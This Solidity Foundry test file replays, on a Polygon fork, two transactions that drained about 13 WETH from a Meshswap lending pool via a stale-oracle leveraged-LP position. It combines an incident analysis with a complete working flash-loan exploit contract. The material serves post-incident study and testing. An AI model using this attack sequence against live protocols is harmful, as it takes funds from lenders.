// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~2K USD (WETH lending pool: 13.03 WETH lent against LP worth less than the debt; attacker +1.4345 WETH)
// Attacker : https://polygonscan.com/address/0xaf3128cd45aaf23a4bd29cfe7251765d442a0611
// Attack Contract : https://polygonscan.com/address/0xad4af796282b6e5eac2af62ec9741e2e7fc3589a (tx 1)
//                   https://polygonscan.com/address/0xd68e108918da255417703a7b00ac7e583c8aea34 (tx 2); both created inside the attack txs
// Vulnerable Contract : https://polygonscan.com/address/0xe5f58007b15cfbc03be9b3a789c1903772a6f467
// Attack Tx : https://polygonscan.com/tx/0x34bcd8d6cd70fb36e9141ac407e34f57bd2550228474c9a3cf1a56097158999b (borrows 2 WETH, +0.2446 WETH)
//             https://polygonscan.com/tx/0x7768fb4c5398a9c8fc0e3010e434d06b36e52cacb2f073eae2e4dae9f2030e0d (borrows 11.03 WETH, +1.1899 WETH)

// @Info
// Vulnerable Contract Code : https://polygonscan.com/address/0xe5f58007b15cfbc03be9b3a789c1903772a6f467#code (Meshswap leveraged
//                            WMATIC/WETH LP, openPositionToken; implementation 0x01ab97a2... is unverified)
// Price oracle : https://polygonscan.com/address/0x036bcd70fba687969934c1014e5919fed2f7e977 (unverified)
// Victim : https://polygonscan.com/address/0x865824c7ddf5a7486fe048bbba2425d9c1f4903d (Meshswap WETH SinglePool, the lenders)

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133222602755957032
//
// openPositionToken(amount0, amount1, borrow0, borrow1, minLp) takes the caller's WMATIC and WETH, borrows more from
// the lending pools, turns everything into WMATIC/WETH LP inside the Meshswap pair (it swaps the surplus token through
// that same pair with a minimum output of 1), and then checks the position's health with the protocol's price oracle.
// The oracle's WMATIC and WETH prices are stored values last written on 2025-07-01 (blocks 73,430,667 and 73,430,661):
// WMATIC 0.1873 USD and WETH 2,483.73 USD, while Chainlink at the attack block says 0.0576 and 1,406.44. The LP price
// is 2*sqrt(reserve0*reserve1*price0*price1)/supply, so the collateral is overvalued 2.40 times (sqrt(3.25*1.77)) and
// the WETH debt only 1.77 times: the health check accepts a position whose LP is really worth less than its debt.
// The pair is tiny (3,162 WMATIC + 0.13 WETH before the attack). The attacker opens a WETH-heavy position, so the
// contract's own swap and liquidity add leave the pair far from the market price; the attacker then sells WMATIC into
// the pair and takes the surplus WETH out. Its own deposit comes back through that trade, and the gap between the debt
// and the real value of the LP is its profit. The position is abandoned; by the stale oracle it still looks healthy,
// so nothing liquidates it. Over the two transactions the lending pool's WETH cash went from 13.0315 to 0.0015.
// The prices the health check reads are not moved by the attacker (they are stale); the pair's reserves are moved only
// to carry the value out. The implementation is unverified: the health check is read from traces and fork runs.
// Each transaction, as in its trace: a Balancer flash loan of WMATIC and WETH; openPositionToken with part of the
// WMATIC and all of the WETH as the deposit and a WETH borrow from the lending pool; the rest of the WMATIC sold into
// the Meshswap pair for WETH; WETH sold on QuickSwap for the WMATIC to repay; both loans repaid.
//   tx 1 (block 99,127,675): loan 20,990 WMATIC + 2 WETH; deposit 2,750 WMATIC + 2 WETH, borrow 2 WETH;
//        sell 18,240 WMATIC; sell 0.872230898867865901 WETH on QuickSwap. Profit 244,606,138,824,449,043 wei WETH.
//   tx 2 (block 99,128,162): loan 110,575.57 WMATIC + 5.8 WETH; deposit 21,570 WMATIC + 5.8 WETH, borrow 11.03 WETH;
//        sell 89,005.57 WMATIC; sell 4.758070694086702743 WETH on QuickSwap. Profit 1,189,896,647,677,290,480 wei WETH.
// The amounts are the attack contracts' call arguments in the traces; each profit is the WETH the attack contract sent
// to the attacker (the Transfer log in the receipt). testExploit replays tx 2, testExploitFirstTx replays tx 1, each
// on a fork one block before its transaction.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory);
}

interface ILeveragedLp {
    function openPositionToken(uint256 amount0, uint256 amount1, uint256 borrow0, uint256 borrow1, uint256 minLp)
        external;
}

interface IBalancerVault {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

contract Meshswap_exp is BaseTestWithBalanceLog {
    IERC20 constant WMATIC = IERC20(0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270);
    IERC20 constant WETH = IERC20(0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619);
    IRouter constant MESH_ROUTER = IRouter(0x10f4A785F458Bc144e3706575924889954946639);
    IRouter constant QUICK_ROUTER = IRouter(0xa5E0829CaCEd8fFDD4De3c43696c57F7D7A678ff);
    ILeveragedLp constant LEV = ILeveragedLp(0xE5f58007b15cFBC03BE9B3A789c1903772a6F467);
    IBalancerVault constant BALANCER = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
    address constant MESH_PAIR = 0x54e911F419e78d3E286c70D28a52933705069A31; // WMATIC/WETH
    address constant WETH_LENDING = 0x865824C7ddF5a7486fe048bbBa2425D9c1F4903D;

    struct Step {
        uint256 loanWmatic; // Balancer flash loan
        uint256 loanWeth;
        uint256 depositWmatic; // openPositionToken(depositWmatic, loanWeth, 0, borrowWeth, 0)
        uint256 borrowWeth;
        uint256 wethSold; // WETH sold on QuickSwap for the WMATIC to repay
    }

    Step step;

    function setUp() public {
        fundingToken = address(WETH);
        vm.label(address(WMATIC), "WMATIC");
        vm.label(address(WETH), "WETH");
        vm.label(address(LEV), "Meshswap leveraged LP");
        vm.label(MESH_PAIR, "Meshswap WMATIC/WETH pair");
        vm.label(WETH_LENDING, "Meshswap WETH SinglePool");
        vm.label(address(BALANCER), "Balancer Vault");
    }

    // tx 2: the larger one.
    function testExploit() public {
        vm.createSelectFork("polygon", 99_128_162 - 1);
        step = Step(110_575_570_205_103_150_333_952, 5.8 ether, 21_569_999_999_999_999_475_712, 11.03 ether, 4_758_070_694_086_702_743);
        uint256 profit = run();
        assertEq(profit, 1_189_896_647_677_290_480);
    }

    // tx 1.
    function testExploitFirstTx() public {
        vm.createSelectFork("polygon", 99_127_675 - 1);
        step = Step(20_990 ether, 2 ether, 2750 ether, 2 ether, 872_230_898_867_865_901);
        uint256 profit = run();
        assertEq(profit, 244_606_138_824_449_043);
    }

    // The fork is chosen inside each test, so the balance log wraps run() and not the test function.
    function run() internal balanceLog returns (uint256 profit) {
        uint256 before = WETH.balanceOf(address(this));
        uint256 cash = WETH.balanceOf(WETH_LENDING);
        address[] memory tokens = new address[](2);
        (tokens[0], tokens[1]) = (address(WMATIC), address(WETH));
        uint256[] memory amounts = new uint256[](2);
        (amounts[0], amounts[1]) = (step.loanWmatic, step.loanWeth);
        BALANCER.flashLoan(address(this), tokens, amounts, "");

        profit = WETH.balanceOf(address(this)) - before;
        emit log_named_decimal_uint("lending pool WETH cash before", cash, 18);
        emit log_named_decimal_uint("lending pool WETH cash after", WETH.balanceOf(WETH_LENDING), 18);
        emit log_named_decimal_uint("attacker WETH profit", profit, 18);
    }

    function receiveFlashLoan(address[] memory, uint256[] memory amounts, uint256[] memory fees, bytes memory)
        external
    {
        require(msg.sender == address(BALANCER));
        // 1. Open the position: deposit part of the WMATIC and all the WETH, borrow WETH from the lending pool.
        WMATIC.approve(address(LEV), step.depositWmatic);
        WETH.approve(address(LEV), step.loanWeth);
        LEV.openPositionToken(step.depositWmatic, step.loanWeth, 0, step.borrowWeth, 0);

        // 2. Sell the rest of the WMATIC into the Meshswap pair, which the open left WETH-heavy.
        uint256 wmaticSold = amounts[0] - step.depositWmatic;
        address[] memory path = new address[](2);
        (path[0], path[1]) = (address(WMATIC), address(WETH));
        WMATIC.approve(address(MESH_ROUTER), wmaticSold);
        MESH_ROUTER.swapExactTokensForTokens(wmaticSold, 0, path, address(this), block.timestamp);

        // 3. Buy back the borrowed WMATIC on QuickSwap.
        (path[0], path[1]) = (address(WETH), address(WMATIC));
        WETH.approve(address(QUICK_ROUTER), step.wethSold);
        QUICK_ROUTER.swapExactTokensForTokens(step.wethSold, amounts[0], path, address(this), block.timestamp);

        // 4. Repay Balancer.
        WMATIC.transfer(address(BALANCER), amounts[0] + fees[0]);
        WETH.transfer(address(BALANCER), amounts[1] + fees[1]);
    }
}
